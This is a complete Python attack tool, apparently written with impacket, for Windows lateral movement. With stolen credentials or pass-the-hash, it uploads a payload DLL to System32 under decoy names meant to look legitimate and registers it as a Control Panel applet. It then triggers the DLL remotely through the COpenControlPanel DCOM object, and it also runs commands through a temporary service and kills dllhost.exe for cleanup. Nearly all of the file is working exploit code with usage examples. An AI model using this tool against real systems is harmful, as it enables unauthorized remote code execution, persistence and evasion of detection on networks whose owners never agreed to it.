#!/usr/bin/env python3
"""
CPL DCOM Trigger - Lateral Movement Tool

Lateral movement technique using COpenControlPanel DCOM object to load DLLs remotely.
The DLL loads in dllhost.exe (COM Surrogate) without spawning cmd.exe/powershell.exe.

Based on research by Kaspersky (Haidar Kabibo):
https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/

KEY FINDINGS:
- First trigger initializes COpenControlPanel (may not load DLL)
- Subsequent triggers reliably load the DLL
- Both HKCU and HKLM work for remote triggering
- DLL loads in dllhost.exe (COM Surrogate)
- Must terminate dllhost.exe before cleanup (it holds the DLL)

Author: Security Research
"""

import sys
import logging
import argparse
import random
import string
import threading
import time

from impacket import uuid
from impacket.dcerpc.v5 import transport, rrp, scmr
from impacket.dcerpc.v5.dcomrt import DCOMConnection, DCOMCALL, IRemUnknown2
from impacket.dcerpc.v5.dcom.oaut import string_to_bin
from impacket.dcerpc.v5.dtypes import LPWSTR, DWORD, NULL
from impacket.smbconnection import SMBConnection
from impacket.uuid import uuidtup_to_bin

logging.basicConfig(level=logging.INFO, format='[%(levelname)s] %(message)s')
logger = logging.getLogger(__name__)

# Constants
KEY_ALL_ACCESS = 0xF003F
REG_EXPAND_SZ = 2

# COM identifiers
CLSID_COpenControlPanel = string_to_bin('06622D85-6856-4460-8DE1-A81921B41C4B')
IID_IOpenControlPanel = uuidtup_to_bin(('D11AD862-66DE-4DF4-BF6C-1F5621996AF1', '0.0'))

# Registry path
CPL_REGISTRY_PATH = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel\\Cpls'

# Default DLL names (verified to NOT exist in Windows)
# These names look legitimate but are not real Windows DLLs
DEFAULT_DLL_NAMES = {
    'hkcu': 'paboressvc.dll',      # Looks like a service component (pa = print/audio)
    'hklm': 'diagsrvc.dll'          # Looks like diagnostics service
}

# Default registry names
DEFAULT_REG_NAMES = {
    'hkcu': 'PrintAssistant',
    'hklm': 'DiagnosticsService'
}


# =============================================================================
# IOpenControlPanel Interface
# =============================================================================

class IOpenControlPanelOpen(DCOMCALL):
    opnum = 3
    structure = (
        ('pszName', LPWSTR),
        ('pszPage', DWORD),
        ('punkSite', DWORD),
    )


class IOpenControlPanel(IRemUnknown2):
    def __init__(self, interface):
        IRemUnknown2.__init__(self, interface)
        self._iid = IID_IOpenControlPanel

    def open(self, cpl_name):
        request = IOpenControlPanelOpen()
        request['pszName'] = cpl_name + '\x00' if cpl_name[-1:] != '\x00' else cpl_name
        request['pszPage'] = 0
        request['punkSite'] = 0
        return self.request(request, iid=self._iid, uuid=self.get_iPid())


# =============================================================================
# CPL Trigger Class
# =============================================================================

class CPLTrigger:
    def __init__(self, target, username, password, domain='', hashes=None):
        self.target = target
        self.username = username
        self.password = password
        self.domain = domain
        self.lmhash = ''
        self.nthash = ''
        
        if hashes:
            if ':' in hashes:
                self.lmhash, self.nthash = hashes.split(':')
            else:
                self.nthash = hashes
                
        self.uploaded_path = None
        self.registry_name = None
        self.use_hklm = False
        self.dllhost_pid = None

    def _get_smb(self):
        smb = SMBConnection(self.target, self.target)
        smb.login(self.username, self.password, self.domain,
                  self.lmhash, self.nthash)
        return smb

    def _get_rrp(self):
        binding = f'ncacn_np:{self.target}[\\pipe\\winreg]'
        rpctransport = transport.DCERPCTransportFactory(binding)
        rpctransport.set_credentials(self.username, self.password,
                                     self.domain, self.lmhash, self.nthash)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(rrp.MSRPC_UUID_RRP)
        return dce

    def _exec_command(self, command):
        """Execute command on target via SMB/SCM (like psexec)"""
        try:
            binding = f'ncacn_np:{self.target}[\\pipe\\svcctl]'
            rpctransport = transport.DCERPCTransportFactory(binding)
            rpctransport.set_credentials(self.username, self.password,
                                         self.domain, self.lmhash, self.nthash)
            dce = rpctransport.get_dce_rpc()
            dce.connect()
            dce.bind(scmr.MSRPC_UUID_SCMR)
            
            # Open SCM
            resp = scmr.hROpenSCManagerW(dce)
            scHandle = resp['lpScHandle']
            
            # Create a temporary service
            svc_name = ''.join(random.choices(string.ascii_letters, k=8))
            try:
                resp = scmr.hRCreateServiceW(
                    dce, scHandle, svc_name, svc_name,
                    lpBinaryPathName=f'cmd.exe /c {command}',
                    dwStartType=scmr.SERVICE_DEMAND_START
                )
                serviceHandle = resp['lpServiceHandle']
            except Exception as e:
                if 'ERROR_SERVICE_EXISTS' in str(e):
                    resp = scmr.hROpenServiceW(dce, scHandle, svc_name)
                    serviceHandle = resp['lpServiceHandle']
                else:
                    raise
            
            # Start service (runs command)
            try:
                scmr.hRStartServiceW(dce, serviceHandle)
            except:
                pass  # Expected to fail after command runs
            
            # Cleanup service
            try:
                scmr.hRDeleteService(dce, serviceHandle)
            except:
                pass
            try:
                scmr.hRCloseServiceHandle(dce, serviceHandle)
            except:
                pass
            
            scmr.hRCloseServiceHandle(dce, scHandle)
            dce.disconnect()
            return True
            
        except Exception as e:
            logger.debug(f"[-] Exec command failed: {e}")
            return False

    def kill_dllhost(self):
        """
        Kill dllhost.exe processes that might be holding the DLL.
        Uses taskkill via remote command execution.
        """
        logger.info("[*] Terminating dllhost.exe processes...")
        
        # Kill all dllhost.exe processes (they will respawn as needed)
        # Using /F to force, /IM for image name
        cmd = 'taskkill /F /IM dllhost.exe'
        
        if self._exec_command(cmd):
            logger.info("[+] Sent kill command for dllhost.exe")
            time.sleep(2)  # Wait for processes to terminate
            return True
        else:
            logger.warning("[!] Failed to kill dllhost.exe via service")
            # Try WMI as fallback
            return self._kill_dllhost_wmi()

    def _kill_dllhost_wmi(self):
        """Kill dllhost using WMI as fallback"""
        try:
            from impacket.dcerpc.v5.dcom import wmi
            from impacket.dcerpc.v5.dcomrt import DCOMConnection
            
            dcom = DCOMConnection(
                self.target,
                self.username,
                self.password,
                self.domain,
                self.lmhash,
                self.nthash
            )
            
            iInterface = dcom.CoCreateInstanceEx(
                wmi.CLSID_WbemLevel1Login,
                wmi.IID_IWbemLevel1Login
            )
            iWbemLevel1Login = wmi.IWbemLevel1Login(iInterface)
            iWbemServices = iWbemLevel1Login.NTLMLogin('//./root/cimv2', NULL, NULL)
            iWbemLevel1Login.RemRelease()
            
            # Execute process termination
            win32Process, _ = iWbemServices.GetObject('Win32_Process')
            
            # Get all dllhost processes
            result = iWbemServices.ExecQuery('SELECT ProcessId FROM Win32_Process WHERE Name = "dllhost.exe"')
            
            for item in result:
                pid = item.ProcessId
                logger.info(f"[*] Terminating dllhost.exe (PID: {pid})")
                try:
                    # Call Terminate method
                    process, _ = iWbemServices.GetObject(f'Win32_Process.Handle="{pid}"')
                    process.Terminate(1)
                except:
                    pass
            
            dcom.disconnect()
            time.sleep(2)
            return True
            
        except Exception as e:
            logger.warning(f"[!] WMI kill failed: {e}")
            return False

    def upload_dll(self, local_path, remote_name=None, use_hklm=False):
        """
        Upload DLL to target's System32 folder via SMB
        
        Args:
            local_path: Local path to DLL file
            remote_name: Name for the DLL on target (default: based on hive)
            use_hklm: Whether using HKLM (affects default name)
            
        Returns:
            Full remote path where DLL was uploaded
        """
        logger.info(f"[*] Uploading DLL: {local_path}")

        with open(local_path, 'rb') as f:
            dll_data = f.read()
        logger.info(f"[*] DLL size: {len(dll_data)} bytes")

        # Use default name based on hive if not specified
        if not remote_name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            remote_name = DEFAULT_DLL_NAMES[hive_key]
        elif not remote_name.lower().endswith('.dll'):
            remote_name += '.dll'
        
        # Put in System32
        remote_path = f"C:\\Windows\\System32\\{remote_name}"
        smb_path = f"Windows\\System32\\{remote_name}"

        logger.info(f"[*] Remote path: {remote_path}")

        smb = self._get_smb()
        tid = smb.connectTree("C$")
        fid = smb.createFile(tid, smb_path)
        smb.writeFile(tid, fid, dll_data)
        smb.closeFile(tid, fid)
        smb.disconnectTree(tid)
        smb.close()

        logger.info(f"[+] DLL uploaded successfully")
        self.uploaded_path = remote_path
        return remote_path

    def register_cpl(self, dll_path, name=None, use_hklm=False):
        """
        Register DLL in Control Panel registry
        
        Args:
            dll_path: Full path to DLL on target
            name: Registry value name (default: based on hive)
            use_hklm: Use HKLM instead of HKCU
        """
        # Use default name based on hive if not specified
        if not name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            name = DEFAULT_REG_NAMES[hive_key]

        self.use_hklm = use_hklm
        self.registry_name = name
        hive = "HKLM" if use_hklm else "HKCU"
        
        logger.info(f"[*] Registering CPL: {hive}\\...\\Cpls\\{name}")
        logger.info(f"[*] Value: {dll_path}")

        dce = self._get_rrp()

        if use_hklm:
            resp = rrp.hOpenLocalMachine(dce)
        else:
            resp = rrp.hOpenCurrentUser(dce)
        hRoot = resp['phKey']

        try:
            resp = rrp.hBaseRegOpenKey(dce, hRoot, CPL_REGISTRY_PATH,
                                       samDesired=KEY_ALL_ACCESS)
            hKey = resp['phkResult']
        except:
            logger.info("[*] Creating registry path...")
            parent_path = 'Software\\Microsoft\\Windows\\CurrentVersion\\Control Panel'
            try:
                resp = rrp.hBaseRegOpenKey(dce, hRoot, parent_path,
                                           samDesired=KEY_ALL_ACCESS)
                hParent = resp['phkResult']
            except:
                base_path = 'Software\\Microsoft\\Windows\\CurrentVersion'
                resp = rrp.hBaseRegOpenKey(dce, hRoot, base_path,
                                           samDesired=KEY_ALL_ACCESS)
                hBase = resp['phkResult']
                resp = rrp.hBaseRegCreateKey(dce, hBase, 'Control Panel')
                hParent = resp['phkResult']
                rrp.hBaseRegCloseKey(dce, hBase)

            resp = rrp.hBaseRegCreateKey(dce, hParent, 'Cpls')
            hKey = resp['phkResult']
            rrp.hBaseRegCloseKey(dce, hParent)

        rrp.hBaseRegSetValue(dce, hKey, name, REG_EXPAND_SZ, dll_path)

        rrp.hBaseRegCloseKey(dce, hKey)
        rrp.hBaseRegCloseKey(dce, hRoot)
        dce.disconnect()

        logger.info(f"[+] Registry entry created")
        return True

    def trigger(self, cpl_name='x', timeout=5):
        """
        Trigger CPL loading via DCOM IOpenControlPanel::Open()
        
        Note: First trigger initializes COpenControlPanel. Subsequent triggers
        reliably load registered CPL DLLs.
        """
        logger.info(f"[*] Triggering via DCOM (timeout={timeout}s)...")

        result = {'success': False, 'error': None}

        def do_trigger():
            dcom = None
            try:
                logger.info(f"[*] Connecting to {self.target}...")
                dcom = DCOMConnection(
                    self.target,
                    self.username,
                    self.password,
                    self.domain,
                    self.lmhash,
                    self.nthash,
                    oxidResolver=True
                )
                logger.info("[+] DCOM connected")

                logger.info("[*] Creating COpenControlPanel instance...")
                iInterface = dcom.CoCreateInstanceEx(
                    CLSID_COpenControlPanel,
                    IID_IOpenControlPanel
                )
                logger.info("[+] Got IOpenControlPanel interface")

                icpanel = IOpenControlPanel(iInterface)

                logger.info(f"[*] Calling Open('{cpl_name}')...")
                resp = icpanel.open(cpl_name)
                logger.info(f"[+] Response: {resp}")
                result['success'] = True

            except Exception as e:
                result['error'] = str(e)
            finally:
                if dcom:
                    try:
                        dcom.disconnect()
                    except:
                        pass

        thread = threading.Thread(target=do_trigger)
        thread.daemon = True
        thread.start()
        thread.join(timeout=timeout)

        if thread.is_alive():
            logger.info(f"[*] Call timed out after {timeout}s (expected)")
        elif result['error']:
            logger.info(f"[*] Call returned: {result['error'][:60]}...")
        
        logger.info(f"[+] Trigger sent!")
        return True

    def cleanup_registry(self, reg_name=None, use_hklm=None):
        """Remove registry entry"""
        name = reg_name or self.registry_name
        hklm = use_hklm if use_hklm is not None else self.use_hklm
        
        if not name:
            logger.warning("[!] No registry name specified")
            return False
            
        hive = "HKLM" if hklm else "HKCU"
        logger.info(f"[*] Removing registry entry: {hive}\\...\\Cpls\\{name}")
        
        try:
            dce = self._get_rrp()
            if hklm:
                resp = rrp.hOpenLocalMachine(dce)
            else:
                resp = rrp.hOpenCurrentUser(dce)
            hRoot = resp['phKey']
            
            resp = rrp.hBaseRegOpenKey(dce, hRoot, CPL_REGISTRY_PATH,
                                       samDesired=KEY_ALL_ACCESS)
            hKey = resp['phkResult']
            
            rrp.hBaseRegDeleteValue(dce, hKey, name)
            
            rrp.hBaseRegCloseKey(dce, hKey)
            rrp.hBaseRegCloseKey(dce, hRoot)
            dce.disconnect()
            
            logger.info(f"[+] Registry entry removed")
            return True
        except Exception as e:
            logger.error(f"[-] Failed to remove registry entry: {e}")
            return False

    def cleanup_file(self, file_path=None):
        """Delete uploaded DLL"""
        path = file_path or self.uploaded_path
        
        if not path:
            logger.warning("[!] No file path specified")
            return False
            
        logger.info(f"[*] Deleting file: {path}")
        
        try:
            if path.upper().startswith("C:\\"):
                smb_path = path[3:]
            else:
                smb_path = path
                
            smb = self._get_smb()
            smb.deleteFile("C$", smb_path)
            smb.close()
            
            logger.info(f"[+] File deleted")
            return True
        except Exception as e:
            logger.error(f"[-] Failed to delete file: {e}")
            return False

    def cleanup(self, registry=True, file=True, reg_name=None, file_path=None, use_hklm=None):
        """
        Cleanup registry entry and/or uploaded file.
        Automatically kills dllhost.exe first to release file handle.
        
        Args:
            registry: Remove registry entry
            file: Delete uploaded DLL
            reg_name: Registry name (uses stored value if not specified)
            file_path: File path (uses stored value if not specified)
            use_hklm: Use HKLM (uses stored value if not specified)
        """
        logger.info("[*] Running cleanup...")
        
        # First, kill dllhost.exe to release file handles
        if file:
            self.kill_dllhost()
        
        success = True
        if registry:
            if not self.cleanup_registry(reg_name, use_hklm):
                success = False
        if file:
            if not self.cleanup_file(file_path):
                success = False
                
        return success

    def execute(self, dll_path=None, remote_name=None, reg_name=None, 
                use_hklm=False, timeout=5, init=False):
        """
        Full execution chain: upload DLL, register, trigger
        
        Args:
            dll_path: Local path to DLL file
            remote_name: Name for DLL in System32 (default: based on hive)
            reg_name: Registry value name (default: based on hive)
            use_hklm: Use HKLM instead of HKCU
            timeout: Timeout for DCOM call in seconds
            init: Run init trigger first (for first-time setup)
        """
        try:
            # Init trigger if requested (first time setup)
            if init:
                logger.info("[*] Running init trigger (first-time setup)...")
                self.trigger(timeout=timeout)
                time.sleep(1)

            # Upload DLL to System32
            if dll_path:
                remote_path = self.upload_dll(dll_path, remote_name, use_hklm)
            else:
                logger.error("[-] Must specify DLL file with -f")
                return False

            # Register in Control Panel Cpls
            self.register_cpl(remote_path, reg_name, use_hklm)

            # Trigger via DCOM
            self.trigger(timeout=timeout)

            logger.info("")
            logger.info("[+] ========================================")
            logger.info("[+] EXECUTION COMPLETE!")
            logger.info("[+] ========================================")
            logger.info(f"[+] DLL Path: {remote_path}")
            logger.info(f"[+] Registry: {'HKLM' if use_hklm else 'HKCU'}\\...\\Cpls\\{self.registry_name}")
            logger.info(f"[+] Process:  dllhost.exe (COM Surrogate)")
            return True

        except Exception as e:
            logger.error(f"[-] Execution failed: {e}")
            import traceback
            traceback.print_exc()
            return False

    def trigger_only(self, timeout=5):
        """Just trigger (assumes DLL already registered)"""
        return self.trigger(timeout=timeout)

    def cleanup_only(self, reg_name=None, file_path=None, use_hklm=False,
                     cleanup_registry=True, cleanup_file=True):
        """
        Standalone cleanup operation
        
        Args:
            reg_name: Registry value name to delete
            file_path: File path to delete
            use_hklm: Use HKLM instead of HKCU
            cleanup_registry: Whether to cleanup registry
            cleanup_file: Whether to cleanup file
        """
        # Set defaults based on hive if not specified
        if not reg_name:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            reg_name = DEFAULT_REG_NAMES[hive_key]
        if not file_path:
            hive_key = 'hklm' if use_hklm else 'hkcu'
            file_path = f"C:\\Windows\\System32\\{DEFAULT_DLL_NAMES[hive_key]}"
            
        self.registry_name = reg_name
        self.uploaded_path = file_path
        self.use_hklm = use_hklm
        
        return self.cleanup(
            registry=cleanup_registry,
            file=cleanup_file
        )


def main():
    banner = """
╔════════════════════════════════════════════════════════════════════╗
║              CPL DCOM Trigger - Lateral Movement                   ║
║                                                                    ║
║  Technique: COpenControlPanel DCOM Object Abuse                    ║
║  Process:   DLL loads in dllhost.exe (COM Surrogate)               ║
║  Registry:  HKCU or HKLM\\...\\Control Panel\\Cpls                   ║
║                                                                    ║
║  Default DLL names:                                                ║
║    HKCU: paboressvc.dll   (Registry: PrintAssistant)               ║
║    HKLM: diagsrvc.dll     (Registry: DiagnosticsService)           ║
║                                                                    ║
║  Based on Kaspersky research by Haidar Kabibo                      ║
╚════════════════════════════════════════════════════════════════════╝
"""
    print(banner)

    parser = argparse.ArgumentParser(
        description='CPL DCOM Trigger for Lateral Movement',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Basic execution (HKCU, default names)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll
  
  # Use HKLM with default names
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --hklm
  
  # Custom DLL name
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll -n customsvc.dll
  
  # With NTLM hash (pass-the-hash)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -H :NTHASH -f payload.dll
  
  # First time setup (init trigger)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --init
  
  # Trigger only (DLL already registered)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --trigger-only
  
  # Execute with cleanup after
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' -f payload.dll --cleanup
  
  # Cleanup only (using default names)
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --cleanup-only
  
  # Cleanup only with custom names
  %(prog)s -i 192.168.1.10 -d DOMAIN -u admin -p 'password' --cleanup-only --reg-name MyEntry --file-path 'C:\\Windows\\System32\\evil.dll'
'''
    )
    
    # Required arguments
    parser.add_argument('-i', '--target', required=True, help='Target IP address')
    parser.add_argument('-u', '--username', required=True, help='Username')
    
    # Authentication (one required)
    auth_group = parser.add_argument_group('Authentication')
    auth_group.add_argument('-p', '--password', help='Password')
    auth_group.add_argument('-H', '--hashes', help='NTLM hashes (LMHASH:NTHASH or :NTHASH)')
    
    # Optional arguments
    parser.add_argument('-d', '--domain', default='', help='Domain name')
    parser.add_argument('-f', '--file', help='Local DLL file to upload')
    parser.add_argument('-n', '--name', help='Name for DLL in System32 (default: paboressvc.dll/diagsrvc.dll)')
    parser.add_argument('--reg-name', help='Registry value name (default: PrintAssistant/DiagnosticsService)')
    
    # Options
    options_group = parser.add_argument_group('Options')
    options_group.add_argument('--hklm', action='store_true', 
                               help='Use HKLM instead of HKCU (default: HKCU)')
    options_group.add_argument('--init', action='store_true',
                               help='Run init trigger first (for first-time setup)')
    options_group.add_argument('--trigger-only', action='store_true',
                               help='Only trigger (skip upload/register)')
    options_group.add_argument('--timeout', type=int, default=5,
                               help='DCOM call timeout in seconds (default: 5)')
    
    # Cleanup options
    cleanup_group = parser.add_argument_group('Cleanup')
    cleanup_group.add_argument('--cleanup', action='store_true',
                               help='Cleanup registry and file after execution')
    cleanup_group.add_argument('--cleanup-only', action='store_true',
                               help='Only cleanup (no execution)')
    cleanup_group.add_argument('--cleanup-registry', action='store_true',
                               help='Cleanup registry entry only')
    cleanup_group.add_argument('--cleanup-file', action='store_true',
                               help='Cleanup uploaded file only')
    cleanup_group.add_argument('--file-path', help='File path for cleanup (default: based on hive)')
    
    # Other
    parser.add_argument('-v', '--verbose', action='store_true', help='Verbose output')

    args = parser.parse_args()

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)

    # Validate authentication
    if not args.password and not args.hashes:
        logger.error("[-] Must specify -p/--password or -H/--hashes")
        sys.exit(1)

    # Validate arguments based on mode
    if not args.trigger_only and not args.cleanup_only and not args.file:
        logger.error("[-] Must specify -f/--file, --trigger-only, or --cleanup-only")
        sys.exit(1)

    # Create trigger instance
    trigger = CPLTrigger(
        target=args.target,
        username=args.username,
        password=args.password or '',
        domain=args.domain,
        hashes=args.hashes
    )

    success = False
    
    try:
        if args.cleanup_only:
            # Cleanup only mode
            do_reg = not args.cleanup_file  # If only file specified, skip registry
            do_file = not args.cleanup_registry  # If only registry specified, skip file
            if not args.cleanup_file and not args.cleanup_registry:
                do_reg = do_file = True  # Default: both
                
            success = trigger.cleanup_only(
                reg_name=args.reg_name,
                file_path=args.file_path,
                use_hklm=args.hklm,
                cleanup_registry=do_reg,
                cleanup_file=do_file
            )
            
        elif args.trigger_only:
            # Just trigger
            success = trigger.trigger_only(timeout=args.timeout)
            
        else:
            # Full execution
            success = trigger.execute(
                dll_path=args.file,
                remote_name=args.name,
                reg_name=args.reg_name,
                use_hklm=args.hklm,
                timeout=args.timeout,
                init=args.init
            )

            # Cleanup if requested after execution
            if success and args.cleanup:
                logger.info("")
                logger.info("[*] Waiting 3 seconds before cleanup...")
                time.sleep(3)
                trigger.cleanup(registry=True, file=True)

    except KeyboardInterrupt:
        logger.info("\n[!] Interrupted")
        success = False
    except Exception as e:
        logger.error(f"[-] Error: {e}")
        import traceback
        traceback.print_exc()
        success = False

    sys.exit(0 if success else 1)


if __name__ == '__main__':
    main()